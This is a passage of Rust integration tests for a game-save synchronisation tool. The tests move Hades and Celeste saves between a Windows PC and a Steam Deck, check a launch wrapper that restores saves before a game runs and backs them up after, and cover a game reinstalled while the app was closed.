                origin: Confidence::Manifest,
                env: EnvKind::WindowsNative,
            }
        })
        .collect();
    files.sort_by(|a, b| a.logical.cmp(&b.logical));
    DetectedGame {
        key: HADES.parse().unwrap(),
        name: "Hades".into(),
        source: GameSource::Steam,
        installed: true,
        steam_cloud: false,
        steam_appid: Some(1145360),
        steam_root: PathBuf::new(),
        install_dir: None,
        proton_prefix: None,
        manifest_titles: Vec::new(),
        registry_ignored: false,
        confidence: Confidence::Manifest,
        files,
        save_locations: vec![SaveLocation::dir(dirs.documents.join("Saved Games/Hades"))],
        truncated: false,
        key_collision: false,
        suggested_key: None,
        classes: Default::default(),
        foreign_prefixes: Vec::new(),
        cloud: Default::default(),
        pending_prefix: None,
        shared: Default::default(),
        incomplete: false,
        aliases: Vec::new(),
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_windows_save_goes_to_a_proton_prefix_and_comes_back() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Windows").await;
    let (pc_host, dirs) = windows_host(&pc.dir.path().join("C"));
    let windows_saves = dirs.documents.join("Saved Games/Hades");
    write_old(&windows_saves.join("Profile1.sav"), b"profil windows");
    write_old(&windows_saves.join("Persistent.sav"), b"persistant");
    sent(
        pc.engine
            .backup(&windows_hades(&dirs), SnapshotReason::Manual)
            .await
            .unwrap(),
    );

    let deck = link(&server, "Steam Deck").await;
    let tree = SteamTree::new(&deck.dir.path().join("home"));
    tree.game(1145360, "Hades");
    let compat = tree.prefix(1145360);
    let mut checker = Checker::new();
    let report = check(&deck, &tree, &mut checker).await;
    assert!(
        matches!(only(&report), Ok(SyncOutcome::Retrieved(_))),
        "{:?}",
        report.outcomes
    );
    let in_prefix = compat.join("pfx/drive_c/users/steamuser/Documents/Saved Games/Hades");
    assert_eq!(fs::read(in_prefix.join("Profile1.sav")).unwrap(), b"profil windows");

    write_old(&in_prefix.join("Profile1.sav"), b"profil deck");
    let from_deck = sent(backup_scanned(&deck, &tree, HADES, SnapshotReason::Auto).await);
    assert!(!from_deck.needs_review);

    let syncer = Syncer::new(&pc.engine, pc_host, idle());
    let outcome = syncer
        .sync_game(
            &windows_hades(&dirs),
            Some(&summary(&pc, HADES).await),
            SyncMode::Background {
                running: false,
                reinstalled: false,
            },
        )
        .await
        .unwrap();
    assert!(matches!(outcome, SyncOutcome::Retrieved(_)), "{outcome:?}");
    assert_eq!(fs::read(windows_saves.join("Profile1.sav")).unwrap(), b"profil deck");
    assert_eq!(fs::read(windows_saves.join("Persistent.sav")).unwrap(), b"persistant");
    assert_eq!(
        pc.engine
            .backup(&windows_hades(&dirs), SnapshotReason::Auto)
            .await
            .unwrap(),
        BackupOutcome::UpToDate
    );
    stop(server).await;
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn the_launch_option_retrieves_runs_the_game_and_saves_after() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"depuis le PC");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);

    let deck = link(&server, "Steam Deck").await;
    let tree = Arc::new(SteamTree::new(&deck.dir.path().join("home")));
    tree.game(504230, "Celeste");
    let save = celeste_saves(&tree).join("0.celeste");
    let seen = root.path().join("vu-par-le-jeu");
    let script = format!(
        "cat '{}' > '{}'; mkdir -p '{}'; printf 'partie du Deck' > '{}'; exit 7",
        save.display(),
        seen.display(),
        celeste_saves(&tree).display(),
        save.display()
    );
    let launcher = |connect: launch::Connect| {
        let scan_tree = Arc::clone(&tree);
        let manifest = Arc::new(manifest());
        Launcher {
            host: tree.host(),
            state: Arc::clone(&deck.state),
            connect,
            scan: Arc::new(move || scan_tree.scan(&manifest)),
            limits: launch::Limits::default(),
        }
    };
    let client = deck.engine.client().clone();
    let code = launch::run(
        launcher(Box::new(move || Ok(client))),
        LaunchRequest {
            game: Some("Celeste".into()),
            command: vec!["sh".into(), "-c".into(), script.clone().into()],
        },
    )
    .await;
    assert_eq!(code, 7, "code de sortie du jeu relayé");
    assert_eq!(fs::read(&seen).unwrap(), b"depuis le PC", "récupéré avant le lancement");
    let on_server = versions(&deck, CELESTE).await;
    assert_eq!(on_server.len(), 2, "sauvegardé après la partie");
    assert_eq!(on_server[0].device_name.as_deref(), Some("Steam Deck"));
    let log = fs::read_to_string(deck.state.dir().join(launch::LOG_FILE)).unwrap();
    assert!(log.contains("récupér"), "{log}");

    stop(server).await;
    fs::remove_file(&seen).unwrap();
    let client = deck.engine.client().clone();
    let started = std::time::Instant::now();
    let code = launch::run(
        launcher(Box::new(move || Ok(client))),
        LaunchRequest {
            game: Some("Celeste".into()),
            command: vec!["sh".into(), "-c".into(), script.into()],
        },
    )
    .await;
    assert_eq!(code, 7);
    assert!(seen.exists(), "serveur injoignable : le jeu démarre quand même");
    assert!(started.elapsed() < Duration::from_secs(30));
    let code = launch::run(
        launcher(Box::new(|| Err("cet appareil n'est relié à aucun serveur".into()))),
        LaunchRequest {
            game: None,
            command: vec!["sh".into(), "-c".into(), "exit 0".into()],
        },
    )
    .await;
    assert_eq!(code, 0);
    let missing = launch::run(
        launcher(Box::new(|| Err("non relié".into()))),
        LaunchRequest {
            game: None,
            command: vec!["/nulle/part/jeu".into()],
        },
    )
    .await;
    assert_eq!(missing, launch::NOT_LAUNCHED);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_game_uninstalled_and_reinstalled_while_the_app_was_closed_is_retrieved() {
    let root = tempfile::tempdir().unwrap();
    let server = start_server(&root.path().join("data"), None).await;
    let pc = link(&server, "PC Salon").await;
    let pc_tree = SteamTree::new(&pc.dir.path().join("home"));
    pc_tree.game(504230, "Celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 1");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Manual).await);
    let deck = link(&server, "Steam Deck").await;
    let deck_tree = SteamTree::new(&deck.dir.path().join("home"));
    deck_tree.game(504230, "Celeste");
    let mut checker = Checker::new();
    assert!(matches!(
        only(&check(&deck, &deck_tree, &mut checker).await),
        Ok(SyncOutcome::Retrieved(_))
    ));
    let deck_save = celeste_saves(&deck_tree).join("0.celeste");
    write_old(&celeste_saves(&pc_tree).join("0.celeste"), b"chapitre 2");
    sent(backup_scanned(&pc, &pc_tree, CELESTE, SnapshotReason::Auto).await);

    let before_launch = SyncMode::BeforeLaunch { reinstalled: false };
    let syncer = Syncer::new(&deck.engine, deck_tree.host(), idle());
    fs::remove_file(&deck_save).unwrap();
    let games = deck_tree.scan(&manifest());
    let gone = syncer
        .sync_game(
            find(&games, CELESTE),
            Some(&summary(&deck, CELESTE).await),
            before_launch,
        )
        .await
        .unwrap();
    assert!(matches!(gone, SyncOutcome::Held(Hold::Missing)), "{gone:?}");

    // Désinstallé puis réinstallé sans que l'app tourne : Steam a réécrit l'appmanifest.
    let manifest_path = deck_tree.root.join("steamapps/appmanifest_504230.acf");
    let text = fs::read(&manifest_path).unwrap();
    fs::write(&manifest_path, text).unwrap();
    let games = deck_tree.scan(&manifest());
    let back = syncer
        .sync_game(
            find(&games, CELESTE),
            Some(&summary(&deck, CELESTE).await),
            before_launch,
        )
        .await
        .unwrap();
    assert!(matches!(back, SyncOutcome::Retrieved(_)), "{back:?}");
    assert_eq!(fs::read(&deck_save).unwrap(), b"chapitre 2");
    stop(server).await;
}
